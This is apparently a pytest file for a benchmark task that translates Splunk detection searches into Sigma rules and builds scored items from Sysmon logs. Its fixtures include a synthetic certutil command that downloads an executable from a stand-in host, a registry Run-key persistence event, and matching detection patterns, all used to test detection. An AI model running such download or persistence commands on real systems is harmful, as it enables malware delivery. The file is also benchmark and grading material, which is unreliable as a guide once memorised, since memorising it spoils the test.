"""Tests for t19 (Sigma rule writing): SPL translation, event conversion, generator."""

from __future__ import annotations

import json
from pathlib import Path
from types import SimpleNamespace

import pytest
import yaml

from cybercti.catalogs.attack import AttackTechnique
from cybercti.data.attack_data import (
    iter_windows_events,
    load_dataset_refs,
    load_sysmon_events,
    parse_lfs_pointer,
)
from cybercti.data.config import GenContext
from cybercti.data.t19_categories import SYSMON_NEW, WINDOWS_B2
from cybercti.scoring import score
from cybercti.tasks import t19
from cybercti.tasks.registry import validate_item


def _macros() -> dict[str, t19.Macro]:
    return {
        "process_certutil": t19.Macro(
            args=(),
            definition=(
                "(Processes.process_name=certutil.exe OR "
                "Processes.original_file_name=CertUtil.exe)"
            ),
        ),
        "security_content_summariesonly": t19.Macro(
            args=(), definition="summariesonly=true"
        ),
    }


def _search(where: str, model: str = "Processes", tail: str = "") -> str:
    return (
        "| tstats `security_content_summariesonly` count min(_time) as firstTime "
        f"FROM datamodel=Endpoint.{model} WHERE {where} BY {model}.dest "
        f"| `drop_dm_object_name({model})` | `x_filter`{tail}"
    )


def _rule(where: str, model: str = "Processes") -> dict:
    category, ast = t19.translate_search(_search(where, model), _macros())
    text = t19.build_rule_yaml(
        title="t",
        description="d",
        techniques=["T1105"],
        logsource=t19.LOGSOURCES[category],
        ast=ast,
        author="a",
        reference="r",
    )
    return yaml.safe_load(text) | {"_text": text}


# SPL translation -----------------------------------------------------------------------


def test_or_binds_tighter_than_and() -> None:
    # SPL: A AND B OR C == A AND (B OR C).
    r = _rule(
        'Processes.process="*a*" AND Processes.process_name=x.exe OR Processes.process_name=y.exe'
    )
    match = t19.compile_rule(r["_text"])
    assert match({"CommandLine": "a", "Image": "C:\\y.exe"})
    assert not match({"CommandLine": "zzz", "Image": "C:\\y.exe"})


def test_macro_expansion_and_modifiers() -> None:
    r = _rule('`process_certutil` Processes.process IN ("*-urlcache*", "*-f *")')
    det = r["detection"]
    assert det["condition"] == "selection_1 and (selection_2 or selection_3)"
    assert det["selection_1"] == {"CommandLine|contains": ["-urlcache", "-f "]}
    assert det["selection_2"] == {"Image|endswith": "\\certutil.exe"}
    assert det["selection_3"] == {"OriginalFileName": "CertUtil.exe"}
    match = t19.compile_rule(r["_text"])
    assert match(
        {"Image": "C:\\Windows\\System32\\CERTUTIL.EXE", "CommandLine": "x -urlcache"}
    )
    assert not match(
        {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "x"}
    )


def test_inner_wildcards_and_metacharacters_use_anchored_regex() -> None:
    r = _rule(
        'Processes.process="*a*b*" Processes.process_name="w?.exe" '
        'Processes.original_file_name="o[1].exe"'
    )
    sel = r["detection"]["selection_1"]
    assert sel["CommandLine|re"] == "(?i)^.*a.*b.*$"
    # endswith is a literal match, so "?" needs no escaping there.
    assert sel["Image|endswith"] == "\\w?.exe"
    # A plain value with fnmatch metacharacters becomes an anchored regex.
    assert sel["OriginalFileName|re"] == "(?i)^o\\[1\\]\\.exe$"
    match = t19.compile_rule(r["_text"])
    ev = {"CommandLine": "xAyBz", "Image": "C:\\w?.exe", "OriginalFileName": "O[1].exe"}
    assert match(ev)
    assert not match(ev | {"Image": "C:\\wx.exe"})
    assert not match(ev | {"OriginalFileName": "o1.exe"})


def test_not_and_not_equal() -> None:
    r = _rule(
        'Processes.process_name=cmd.exe NOT Processes.parent_process_name IN ("explorer.exe")'
    )
    match = t19.compile_rule(r["_text"])
    assert match({"Image": "C:\\cmd.exe", "ParentImage": "C:\\svchost.exe"})
    assert not match({"Image": "C:\\cmd.exe", "ParentImage": "C:\\explorer.exe"})
    r2 = _rule("Processes.process_name=cmd.exe Processes.process!=*/c*")
    assert "filter_1" in r2["detection"]


def test_registry_fields() -> None:
    r = _rule(
        'Registry.registry_path="*\\\\Run\\\\*" Registry.registry_value_data="0x00000001" '
        "Registry.action=modified",
        model="Registry",
    )
    match = t19.compile_rule(r["_text"])
    ev = {
        "EventType": "SetValue",
        "TargetObject": "HKLM\\X\\Run\\a",
        "Details": "DWORD (0x00000001)",
    }
    assert match(ev)
    assert not match(ev | {"EventType": "CreateKey"})


@pytest.mark.parametrize(
    "search",
    [
        _search("Processes.process_name=a.exe", tail=" | where count > 5"),
        _search("Processes.process_name=a.exe", tail=" | lookup x y"),
        _search("Processes.dest=a"),
        _search("NOT Processes.process_name=a.exe"),
        "| tstats count FROM datamodel=Network_Traffic WHERE x=1 BY y",
    ],
)
def test_unsupported_searches_are_rejected(search: str) -> None:
    with pytest.raises(t19.UnsupportedSearch):
        t19.translate_search(search, _macros())


def test_behaviour_hint_removes_only_technique_ids() -> None:
    assert t19.behaviour_hint("Detect Mshta T1218.005 Inline HTA - T1218") == (
        "Detect Mshta Inline HTA"
    )


# Event conversion -----------------------------------------------------------------------

_NS = "xmlns='http://schemas.microsoft.com/win/2004/08/events/event'"


def _sysmon(eid: int, **data: str) -> str:
    fields = "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in data.items())
    return (
        f"<Event {_NS}><System><Provider Name='Microsoft-Windows-Sysmon'/>"
        f"<EventID>{eid}</EventID><Channel>Microsoft-Windows-Sysmon/Operational</Channel>"
        f"<Computer>h</Computer></System><EventData>{fields}<Data Name='Hashes'>SHA1=AA</Data>"
        f"</EventData></Event>"
    )


def test_event_parsing_unescapes_and_trims(tmp_path: Path) -> None:
    text = _sysmon(
        1, Image="C:\\a.exe", CommandLine="a.exe &quot;x&quot; &amp;&amp; &lt;b&gt;"
    )
    (ev,) = list(iter_windows_events(text))
    assert ev["CommandLine"] == 'a.exe "x" && <b>'
    assert ev["EventID"] == 1
    log = tmp_path / "x.log"
    log.write_text(text + "\n" + _sysmon(3, Image="C:\\a.exe") + "\n")
    events = load_sysmon_events(log)
    assert events == [
        {"EventID": 1, "Image": "C:\\a.exe", "CommandLine": 'a.exe "x" && <b>'}
    ]


def test_lfs_pointer() -> None:
    oid = "b" * 64
    text = f"version https://git-lfs.github.com/spec/v1\noid sha256:{oid}\nsize 1953\n"
    assert parse_lfs_pointer(text) == (oid, 1953)
    assert parse_lfs_pointer("hello") is None


# Generator on a synthetic source tree --------------------------------------------------


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _detection(
    name: str, did: str, created: str, tech: str, search: str, log: str
) -> str:
    return yaml.safe_dump(
        {
            "name": name,
            "id": did,
            "creation_date": created,
            "status": "production",
            "author": "Splunk",
            "description": f"The following analytic detects {name.lower()}. More text.",
            "search": search,
            "mitre_attack_id": [tech],
            "tests": [
                {
                    "name": "True Positive Test - Sysmon",
                    "attack_data": [
                        {
                            "data": "https://media.githubusercontent.com/media/splunk/attack_data/"
                            f"master/{log}",
                            "source": "XmlWinEventLog:Microsoft-Windows-Sysmon/Operational",
                            "sourcetype": "XmlWinEventLog",
                        }
                    ],
                }
            ],
        }
    )


def _descriptor(
    root: Path, folder: str, date: str, tech: str, log: str, events: list[str]
) -> None:
    _write(
        root / "repo" / folder / "d.yml",
        yaml.safe_dump(
            {
                "author": "x",
                "id": folder,
                "date": date,
                "description": "d",
                "environment": "attack_range",
                "mitre_technique": [tech],
                "datasets": [
                    {
                        "name": "sysmon",
                        "path": "/" + log,
                        "sourcetype": "XmlWinEventLog",
                        "source": "XmlWinEventLog:Microsoft-Windows-Sysmon/Operational",
                    }
                ],
            }
        ),
    )
    _write(root / "logs" / log, "\n".join(events) + "\n")


@pytest.fixture()
def synthetic_ctx(tmp_path: Path) -> GenContext:
    raw = tmp_path / "raw"
    sc = raw / "sources" / "splunk_security_content" / "repo"
    ad = raw / "sources" / "splunk_attack_data"
    _write(
        sc / "macros" / "process_certutil.yml",
        "name: process_certutil\ndefinition: (Processes.process_name=certutil.exe OR "
        "Processes.original_file_name=CertUtil.exe)\n",
    )
    _write(
        sc / "macros" / "security_content_summariesonly.yml",
        "name: security_content_summariesonly\ndefinition: summariesonly=true\n",
    )
    log_a = "datasets/attack_techniques/T1105/atomic/windows-sysmon.log"
    log_b = "datasets/attack_techniques/T1547.001/atomic/windows-sysmon.log"
    log_n = "datasets/attack_techniques/T1082/atomic/windows-sysmon.log"
    log_new = "datasets/attack_techniques/T1016/new/windows-sysmon.log"
    _write(
        sc / "detections" / "endpoint" / "certutil_download.yml",
        _detection(
            "Windows File Download Via CertUtil",
            "aaaaaaaa-0000-0000-0000-000000000001",
            "2021-03-24",
            "T1105",
            _search(
                '`process_certutil` Processes.process IN ("*-urlcache*", "*-URL *")'
            ),
            log_a,
        ),
    )
    _write(
        sc / "detections" / "endpoint" / "run_key.yml",
        _detection(
            "Windows Run Key Persistence Via Registry Run Keys / Startup Folder",
            "aaaaaaaa-0000-0000-0000-000000000002",
            "2025-09-01",
            "T1547.001",
            _search(
                'Registry.registry_path="*\\\\CurrentVersion\\\\Run\\\\*" '
                'Registry.registry_value_data="*\\\\Temp\\\\*"',
                model="Registry",
            ),
            log_b,
        ),
    )
    _write(
        sc / "detections" / "endpoint" / "stats_rule.yml",
        _detection(
            "Excessive Certutil",
            "aaaaaaaa-0000-0000-0000-000000000003",
            "2021-03-24",
            "T1105",
            _search("`process_certutil`", tail=" | where count > 10"),
            log_a,
        ),
    )
    _write(
        sc / "detections" / "endpoint" / "broad_rule.yml",
        _detection(
            "Any Svchost Process",
            "aaaaaaaa-0000-0000-0000-000000000004",
            "2021-03-24",
            "T1105",
            _search('Processes.process_name="svchost*"'),
            log_a,
        ),
    )
    noise = [
        _sysmon(
            1,
            Image=f"C:\\Windows\\System32\\svchost{i}.exe",
            CommandLine=f"svchost -k {i}",
        )
        for i in range(30)
    ]
    attack = [
        _sysmon(
            1,
            Image="C:\\Windows\\System32\\certutil.exe",
            CommandLine=f"certutil.exe -urlcache -split -f http://10.0.0.{i}/a.exe a.exe",
            ParentImage="C:\\Windows\\System32\\cmd.exe",
        )
        for i in range(3)
    ]
    benign_certutil = _sysmon(
        1,
        Image="C:\\Windows\\System32\\certutil.exe",
        CommandLine="certutil -hashfile a.txt",
    )
    reg_attack = _sysmon(
        13,
        EventType="SetValue",
        Image="C:\\a.exe",
        TargetObject="HKU\\S\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd",
        Details="C:\\Users\\u\\AppData\\Local\\Temp\\upd.exe",
    )
    reg_noise = [
        _sysmon(
            13,
            EventType="SetValue",
            Image="C:\\svc.exe",
            TargetObject=f"HKLM\\System\\CurrentControlSet\\Services\\s{i}\\Start",
            Details="DWORD (0x00000002)",
        )
        for i in range(10)
    ]
    _descriptor(
        ad,
        "datasets/attack_techniques/T1105/atomic",
        "2021-01-01",
        "T1105",
        log_a,
        noise[:10] + attack,
    )
    _descriptor(
        ad,
        "datasets/attack_techniques/T1547.001/atomic",
        "2025-08-01",
        "T1547.001",
        log_b,
        noise[:5] + [reg_attack] + reg_noise[:3],
    )
    _descriptor(
        ad,
        "datasets/attack_techniques/T1082/atomic",
        "2022-01-01",
        "T1082",
        log_n,
        noise[10:] + [benign_certutil] + reg_noise[3:],
    )
    new_event = _sysmon(
        1, Image="C:\\post_cutoff_only.exe", CommandLine="post cutoff only"
    )
    _descriptor(
        ad,
        "datasets/attack_techniques/T1016/new",
        "2025-10-01",
        "T1016",
        log_new,
        [new_event],
    )

    techniques = {
        tid: AttackTechnique(
            id=tid, name=name, parent_id=None, tactics=(), is_subtechnique=False
        )
        for tid, name in [
            ("T1105", "Ingress Tool Transfer"),
            ("T1547.001", "Registry Run Keys / Startup Folder"),
            ("T1547", "Boot or Logon Autostart Execution"),
        ]
    }
    ctx = GenContext(
        cutoff_date="2025-07-01",
        seed=42,
        split_seed=42,
        dev_fraction=0.0,
        undated_test_fraction=0.1,
        raw_dir=raw,
    )
    ctx.__dict__["catalogs"] = SimpleNamespace(
        attack=SimpleNamespace(techniques=techniques)
    )
    return ctx


def test_generate_synthetic(synthetic_ctx: GenContext) -> None:
    items = t19.generate(synthetic_ctx)
    by_src = {i.meta.extra["detection_path"].rsplit("/", 1)[1]: i for i in items}
    assert set(by_src) == {"certutil_download.yml", "run_key.yml"}
    assert t19.LAST_DROPS.reasons["search not translatable"] == 1
    assert t19.LAST_DROPS.reasons["gold fires on over 10% of normal candidates"] == 1

    train, test = by_src["certutil_download.yml"], by_src["run_key.yml"]
    assert train.split == "train" and train.meta.train_ok is True
    assert test.split == "test" and test.meta.train_ok is False
    assert train.meta.source_id == "aaaaaaaa-0000-0000-0000-000000000001"
    assert train.meta.date == "2021-03-24"
    assert test.meta.extra["logsource"] == {
        "product": "windows",
        "category": "registry_set",
    }

    for item in items:
        validate_item(item)
        extra = item.meta.extra
        assert extra["attack_events"] and extra["normal_events"]
        # The gold answer earns full credit on its own item.
        assert score(item, item.answer).score == 1.0
        # A rule that fires on everything earns at most 0.2.
        field = "CommandLine" if item is train else "TargetObject"
        catch_all = yaml.safe_dump(
            {
                "title": "x",
                "logsource": extra["logsource"],
                "tags": [f"attack.{extra['technique'].lower()}"],
                "detection": {
                    "sel": {f"{field}|contains": ["\\", " ", "a", "e"]},
                    "condition": "sel",
                },
            }
        )
        assert score(item, json.dumps({"rule": catch_all})).score <= 0.2 + 1e-9

    # Attack events are the three certutil downloads; the benign certutil run and
    # svchost noise are normal events.
    assert len(train.meta.extra["attack_events"]) == 3
    normal_lines = [e.get("CommandLine", "") for e in train.meta.extra["normal_events"]]
    assert "certutil -hashfile a.txt" in normal_lines
    # Train normals never come from logs dated on or after the cutoff.
    assert "post cutoff only" not in normal_lines
    # Test normals may.
    assert len(test.meta.extra["attack_events"]) == 1


def test_prompts_do_not_leak_the_answer(synthetic_ctx: GenContext) -> None:
    for item in t19.generate(synthetic_ctx):
        user = item.prompt[-1].content
        rule = yaml.safe_load(item.parsed_answer()["rule"])
        assert item.meta.extra["technique"] in user
        assert '{"rule":' in user
        assert "selection" not in user and "condition" not in user
        assert rule["description"] not in user
        for ev in item.meta.extra["attack_events"]:
            for value in ev.values():
                if isinstance(value, str) and len(value) > 15:
                    assert value not in user
        hint = user.split("Behaviour to detect: ", 1)[1].split("\n", 1)[0]
        assert hint == item.meta.extra["detection_name"] and "T1" not in hint


def test_generate_is_deterministic(synthetic_ctx: GenContext) -> None:
    a = [i.model_dump_json() for i in t19.generate(synthetic_ctx)]
    b = [i.model_dump_json() for i in t19.generate(synthetic_ctx)]
    assert a == b
    other = synthetic_ctx.with_seed(7)
    other.__dict__["catalogs"] = synthetic_ctx.catalogs
    c = [i.model_dump_json() for i in t19.generate(other)]
    assert [json.loads(x)["split"] for x in c] == [json.loads(x)["split"] for x in a]


def test_dataset_refs_prefer_current_descriptor(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    _write(
        repo / "datasets/x/a.yml",
        "id: 1\ndate: '2022-01-01'\nmitre_technique: [T1105]\ndatasets:\n"
        "- name: a\n  path: /datasets/x/a.log\n  sourcetype: XmlWinEventLog\n"
        "  source: XmlWinEventLog:Security\n",
    )
    _write(
        repo / "datasets/x/a_old.yml",
        "id: 2\ndate: '2020-01-01'\ndataset:\n"
        "- https://media.githubusercontent.com/media/splunk/attack_data/master/datasets/x/a.log\n"
        "sourcetypes: [XmlWinEventLog]\n",
    )
    (ref,) = load_dataset_refs(repo)
    assert ref.descriptor == "datasets/x/a.yml" and ref.channel == "security"
    assert ref.date == "2022-01-01" and ref.techniques == ("T1105",)


# Options for later benchmark versions ---------------------------------------------------

_RUN_KEY = "aaaaaaaa-0000-0000-0000-000000000002"
_STATS = "aaaaaaaa-0000-0000-0000-000000000003"
_LOG_B = "datasets/attack_techniques/T1547.001/atomic/windows-sysmon.log"


def _relabel_as_security(ctx: GenContext) -> Path:
    ad = ctx.source_dir("splunk_attack_data")
    yml = ad / "repo" / "datasets/attack_techniques/T1547.001/atomic/d.yml"
    text = yml.read_text(encoding="utf-8")
    yml.write_text(
        text.replace(
            "XmlWinEventLog:Microsoft-Windows-Sysmon/Operational",
            "XmlWinEventLog:Security",
        ),
        encoding="utf-8",
    )
    return ad


def test_content_channel_accepts_a_mislabelled_test_log(synthetic_ctx: GenContext) -> None:
    _relabel_as_security(synthetic_ctx)
    default = {i.meta.source_id: i for i in t19.generate(synthetic_ctx)}
    assert _RUN_KEY not in default
    assert t19.LAST_DROPS.reasons["test log not downloaded"] == 1
    fixed = {
        i.meta.source_id: i for i in t19.generate(synthetic_ctx, content_channel=True)
    }
    assert set(fixed) == set(default) | {_RUN_KEY}
    # Other items, including their normal events, do not change.
    for key, item in default.items():
        assert fixed[key].to_jsonl_line() == item.to_jsonl_line()


def test_extra_log_root_needs_content_channel(
    synthetic_ctx: GenContext, tmp_path: Path
) -> None:
    ad = synthetic_ctx.source_dir("splunk_attack_data")
    extra = tmp_path / "fetched"
    (extra / _LOG_B).parent.mkdir(parents=True)
    (ad / "logs" / _LOG_B).rename(extra / _LOG_B)
    off = t19.generate(synthetic_ctx, extra_log_roots=[extra])
    assert _RUN_KEY not in {i.meta.source_id for i in off}
    on = t19.generate(
        synthetic_ctx,
        content_channel=True,
        extra_log_roots=[extra],
        only_ids={_RUN_KEY},
    )
    assert [i.meta.source_id for i in on] == [_RUN_KEY]


def test_drafted_rule_passes_the_same_checks(synthetic_ctx: GenContext) -> None:
    good = t19.Draft(
        "process_creation",
        {
            "selection": {
                "Image|endswith": "\\certutil.exe",
                "CommandLine|contains": "-urlcache",
            },
            "condition": "selection",
        },
    )
    (item,) = t19.generate(synthetic_ctx, drafts={_STATS: good})
    assert item.meta.source_id == _STATS
    assert len(item.meta.extra["attack_events"]) == 3
    assert score(item, item.answer).score == 1.0
    validate_item(item)

    dead = t19.Draft(
        "process_creation",
        {"selection": {"CommandLine|contains": "nothing-here"}, "condition": "selection"},
    )
    assert t19.generate(synthetic_ctx, drafts={_STATS: dead}) == []
    (reason,) = t19.LAST_DROPS.by_detection.values()
    assert reason == "gold matches no event in its test logs"


def test_any_declared_source_reads_a_security_declared_test_log(synthetic_ctx: GenContext) -> None:
    sc = synthetic_ctx.source_dir("splunk_security_content") / "repo"
    path = sc / "detections" / "endpoint" / "run_key.yml"
    text = path.read_text(encoding="utf-8")
    path.write_text(
        text.replace("XmlWinEventLog:Microsoft-Windows-Sysmon/Operational", "XmlWinEventLog:Security"),
        encoding="utf-8",
    )
    without = t19.generate(synthetic_ctx, content_channel=True)
    assert _RUN_KEY not in {i.meta.source_id for i in without}
    with_flag = t19.generate(synthetic_ctx, content_channel=True, any_declared_source=True)
    assert _RUN_KEY in {i.meta.source_id for i in with_flag}
    with pytest.raises(ValueError):
        t19.generate(synthetic_ctx, any_declared_source=True)


def test_extra_category_items_need_enough_distinct_normal_behaviours(synthetic_ctx: GenContext) -> None:
    logs = synthetic_ctx.source_dir("splunk_attack_data") / "logs" / "datasets/attack_techniques"
    with open(logs / "T1105/atomic/windows-sysmon.log", "a", encoding="utf-8") as fh:
        fh.write(_sysmon(7, Image="C:\\a.exe", ImageLoaded="C:\\Temp\\evil.dll") + "\n")
    with open(logs / "T1082/atomic/windows-sysmon.log", "a", encoding="utf-8") as fh:
        # three behaviours; the second one twice with another user, and the attack's own once
        for dll, user in (("a", "u"), ("b", "u"), ("b", "v"), ("c", "u")):
            fh.write(_sysmon(7, Image="C:\\x.exe", ImageLoaded=f"C:\\{dll}.dll", User=user) + "\n")
        fh.write(_sysmon(7, Image="C:\\a.exe", ImageLoaded="C:\\Temp\\evil.dll", User="w") + "\n")
    draft = t19.Draft("image_load", {"s": {"ImageLoaded|endswith": "\\evil.dll"}, "condition": "s"})
    frozen = [i.to_jsonl_line() for i in t19.generate(synthetic_ctx)]
    with_extra = t19.generate(synthetic_ctx, extra_categories=SYSMON_NEW)
    assert [i.to_jsonl_line() for i in with_extra] == frozen

    assert t19.generate(synthetic_ctx, drafts={_STATS: draft}, extra_categories=SYSMON_NEW) == []
    assert list(t19.LAST_DROPS.by_detection.values()) == ["normal pool below the floor"]
    (item,) = t19.generate(synthetic_ctx, drafts={_STATS: draft}, extra_categories=SYSMON_NEW, min_normal=3)
    assert item.meta.extra["logsource"] == {"product": "windows", "category": "image_load"}
    assert len(item.meta.extra["normal_events"]) == 3
    assert "ImageLoaded" in item.prompt[1].content
    assert score(item, item.answer).score == 1.0
    validate_item(item)


def test_security_category_takes_its_pool_from_security_logs(synthetic_ctx: GenContext) -> None:
    ad = synthetic_ctx.source_dir("splunk_attack_data")

    def event(image: str) -> str:
        return _sysmon(4688, NewProcessName=image, CommandLine=image).replace(
            "Microsoft-Windows-Sysmon/Operational", "Security"
        )

    for folder, tech, images in (("sec", "T1105", ["C:\\evil.exe"]), ("benign", "T1082", ["C:\\a.exe", "C:\\b.exe"])):
        log = f"datasets/attack_techniques/{tech}/{folder}/windows-security.log"
        _descriptor(ad, f"datasets/attack_techniques/{tech}/{folder}", "2022-01-01", tech, log,
                    [event(i) for i in images])
        yml = ad / "repo" / f"datasets/attack_techniques/{tech}/{folder}/d.yml"
        yml.write_text(
            yml.read_text(encoding="utf-8").replace("XmlWinEventLog:Microsoft-Windows-Sysmon/Operational",
                                                    "XmlWinEventLog:Security"),
            encoding="utf-8",
        )
    det = synthetic_ctx.source_dir("splunk_security_content") / "repo/detections/endpoint/stats_rule.yml"
    det.write_text(
        det.read_text(encoding="utf-8")
        .replace("datasets/attack_techniques/T1105/atomic/windows-sysmon.log",
                 "datasets/attack_techniques/T1105/sec/windows-security.log")
        .replace("XmlWinEventLog:Microsoft-Windows-Sysmon/Operational", "XmlWinEventLog:Security"),
        encoding="utf-8",
    )
    draft = t19.Draft("security_4688", {"s": {"NewProcessName|endswith": "\\evil.exe"}, "condition": "s"})
    (item,) = t19.generate(
        synthetic_ctx, content_channel=True, any_declared_source=True, drafts={_STATS: draft},
        extra_categories=WINDOWS_B2, min_normal=2,
    )
    assert item.meta.extra["logsource"] == {"product": "windows", "service": "security"}
    assert [e["NewProcessName"] for e in item.meta.extra["normal_events"]] == ["C:\\a.exe", "C:\\b.exe"]
    assert "Sysmon" not in item.prompt[0].content
    assert score(item, item.answer).score == 1.0
    validate_item(item)


# The frozen Stage 3 build ----------------------------------------------------------------


def test_frozen_items_rebuild_byte_for_byte() -> None:
    """Runs only where the pinned sources and the frozen files are (CYBERCTI_RAW_DIR)."""
    ctx = GenContext.from_config()
    frozen = ctx.raw_dir.parent / "processed" / "stage3" / "2025-07-01" / "tasks"
    if not (frozen / "t19_test.jsonl").is_file() or not (
        ctx.source_dir("splunk_attack_data") / "logs"
    ).is_dir():
        pytest.skip("frozen Stage 3 files or pinned sources not present")
    items = t19.generate(ctx)
    for split in ("train", "dev", "test"):
        built = "".join(i.to_jsonl_line() + "\n" for i in items if i.split == split)
        assert built.encode() == (frozen / f"t19_{split}.jsonl").read_bytes(), split
